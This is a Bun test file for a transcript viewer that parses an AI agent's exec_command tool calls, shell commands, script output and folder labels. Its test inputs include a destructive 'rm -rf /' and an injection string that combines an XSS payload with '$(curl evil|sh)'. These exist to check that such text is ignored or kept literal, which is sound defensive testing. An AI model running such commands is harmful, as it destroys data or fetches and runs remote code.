import { describe, expect, test } from "bun:test";
import {
	commandRun,
	execCalls,
	folderLabel,
	scriptResult,
} from "../src/transcripts/command.ts";
import { describeCall } from "../src/transcripts/describe.ts";

describe("Codex script & command formatting", () => {
	test.each([
		[
			'const r = await tools.exec_command({cmd: "bun test auth", workdir: "/w/demo", max_output_tokens: 2000});\ntext(JSON.stringify(r));',
			[{ cmd: "bun test auth", cwd: "/w/demo" }],
		],
		[
			"await tools.exec_command(`git status`);\nawait tools.exec_command('ls -la', { yield_time_ms: 5 });\nconst [a, b] = await Promise.all([tools.exec_command({ cmd: `rg -n foo` }), tools.exec_command({ cmd: \"wc -l x\" })]);",
			[
				{ cmd: "git status" },
				{ cmd: "ls -la" },
				{ cmd: "rg -n foo" },
				{ cmd: "wc -l x" },
			],
		],
		[
			'tools.exec_command({cmd: "echo \\"hi\\" it\\\'s\\n\\u0041\\x42"}); tools.exec_command({cmd: `cat <<\'EOF\'\nline \\`x\\`\nEOF`});',
			[{ cmd: 'echo "hi" it\'s\nAB' }, { cmd: "cat <<'EOF'\nline `x`\nEOF" }],
		],
		[
			// biome-ignore lint/suspicious/noTemplateCurlyInString: JavaScript source as test input
			'const repo = "/w/demo";\nconst cmd = "make";\nawait tools.exec_command({ cmd, workdir: repo });\nawait tools.exec_command({ cmd: `git -C ${repo} log` });\nawait tools.exec_command(cmd);',
			[
				{ cmd: "make", cwd: "/w/demo" },
				{ cmd: "git -C /w/demo log" },
				{ cmd: "make" },
			],
		],
		[
			// biome-ignore lint/suspicious/noTemplateCurlyInString: JavaScript source as test input
			"for (const f of files) await tools.exec_command({ cmd: `cat ${f}` });\nawait tools.exec_command({ cmd: base + ' --watch' });\nawait tools.exec_command({ ...opts });\nawait tools.exec_command(build());",
			[
				// biome-ignore lint/suspicious/noTemplateCurlyInString: JavaScript source as test input
				{ call: "tools.exec_command({ cmd: `cat ${f}` })" },
				{ call: "tools.exec_command({ cmd: base + ' --watch' })" },
				{ call: "tools.exec_command({ ...opts })" },
				{ call: "tools.exec_command(build())" },
			],
		],
		[
			'// tools.exec_command({cmd: "rm -rf /"})\n/* tools.exec_command("x") */\nconst s = "tools.exec_command({cmd: \'nope\'})";\nmytools.exec_command("no"); a.tools.exec_command("no");\ntools.exec_command("yes");',
			[{ cmd: "yes" }],
		],
		[
			'tools.exec_command({["cmd"]: "x"}); tools.exec_command({get cmd() { return "x" }})',
			[
				{ call: 'tools.exec_command({["cmd"]: "x"})' },
				{ call: 'tools.exec_command({get cmd() { return "x" }})' },
			],
		],
	] as const)("execCalls handles %#", (src, expected) => {
		expect(execCalls(src)).toEqual([...expected]);
	});

	test("execCalls bounds huge/unterminated scripts and keeps evil text literal", () => {
		expect(execCalls("const x = 1; text(String(x));")).toEqual([]);
		expect(execCalls('tools.exec_command({cmd: "unterminated')).toEqual([]);
		expect(
			execCalls('tools.exec_command({cmd: "a"}); tools.exec_command({cmd: "b"'),
		).toEqual([{ cmd: "a" }]);
		expect(commandRun("exec", "text('hi')")).toBeNull();
		const evil = "<img src=x onerror=alert(1)>$(curl evil|sh)`id`";
		expect(
			execCalls(`tools.exec_command({cmd: ${JSON.stringify(evil)}})`)[0],
		).toEqual({
			cmd: evil,
		});
		expect(
			execCalls('tools.exec_command({cmd: "true"});\n'.repeat(500)),
		).toHaveLength(50);
	});

	test("commandRun, describeCall, scriptResult & folderLabel", () => {
		expect(
			commandRun("Bash", {
				command: "bun run dev",
				description: "Start the dev server",
				run_in_background: true,
			}),
		).toEqual({
			steps: [{ cmd: "bun run dev" }],
			description: "Start the dev server",
			background: true,
		});
		expect(commandRun("exec_command", { cmd: "ls", workdir: "web" })).toEqual({
			steps: [{ cmd: "ls", cwd: "web" }],
		});
		expect(
			commandRun("local_shell", {
				command: ["bash", "-lc", "make test"],
				working_directory: "/w/demo",
			}),
		).toEqual({ steps: [{ cmd: "make test", cwd: "/w/demo" }] });
		expect(
			commandRun("bash", { command: "git log", i: "Check history" }),
		).toEqual({ steps: [{ cmd: "git log" }], description: "Check history" });
		expect(
			commandRun("bash", { command: "bun test", description: "Run tests" })
				?.description,
		).toBe("Run tests");
		expect(commandRun("BashOutput", { bash_id: "b1" })).toBeNull();

		expect(
			describeCall(
				"exec",
				'await tools.exec_command({cmd: "bun test auth"}); await tools.exec_command({cmd: "git diff"});',
			),
		).toMatchObject({
			verb: "Ran",
			target: { text: "bun test auth", as: "cmd" },
			facts: ["+1 more"],
		});
		expect(describeCall("exec", "text(1)")).toMatchObject({
			verb: "Ran script",
			target: { as: "code", lang: "javascript", text: "text(1)" },
		});
		expect(
			describeCall("eval", {
				language: "python",
				code: 'print("a  b")\nprint(2)',
			}).target,
		).toEqual({ as: "code", lang: "python", text: 'print("a  b") …' });
		expect(
			describeCall("eval", {
				language: "python",
				code: "print(1)",
				title: "Print one",
			}).target,
		).toEqual({ as: "text", text: "Print one" });

		expect(
			scriptResult(
				'Script completed\nWall time 1.2 s\nOutput:\n{"chunk_id":"a","wall_time_seconds":0.1,"exit_code":0,"output":"ok\\n","original_token_count":1}\n{"chunk_id":"b","wall_time_seconds":0.1,"exit_code":2,"output":"bad\\n","original_token_count":1}',
			),
		).toMatchObject({
			wallMs: 1200,
			parts: [
				{ output: "ok\n", exitCode: 0 },
				{ output: "bad\n", exitCode: 2 },
			],
			output: "ok\nbad",
		});
		const plain = scriptResult(
			'Script completed\nWall time 0.1 s\nOutput:\nhello\n{"a":1}',
		);
		expect(plain.parts).toBeUndefined();
		expect(plain.output).toBe('hello\n{"a":1}');
		expect(scriptResult("plain").output).toBe("plain");

		expect(folderLabel("/w/demo", "/w/demo")).toEqual({
			text: "demo",
			title: "/w/demo",
		});
		expect(folderLabel("/w/demo/web/", "/w/demo")).toEqual({
			text: "web/",
			title: "/w/demo/web",
		});
		expect(folderLabel("/Users/sam/notes", "/w/demo")?.text).toBe("~/notes");
		expect(folderLabel("/home/sam", null)?.text).toBe("~");
		expect(folderLabel("/srv/app", "/w/demo")?.text).toBe("/srv/app");
		expect(folderLabel("web", "/w/demo")?.text).toBe("web/");
		expect(folderLabel("/w/demo-2", "/w/demo")?.text).toBe("/w/demo-2");
		expect(folderLabel(undefined, "/w/demo")).toBeNull();
	});
});
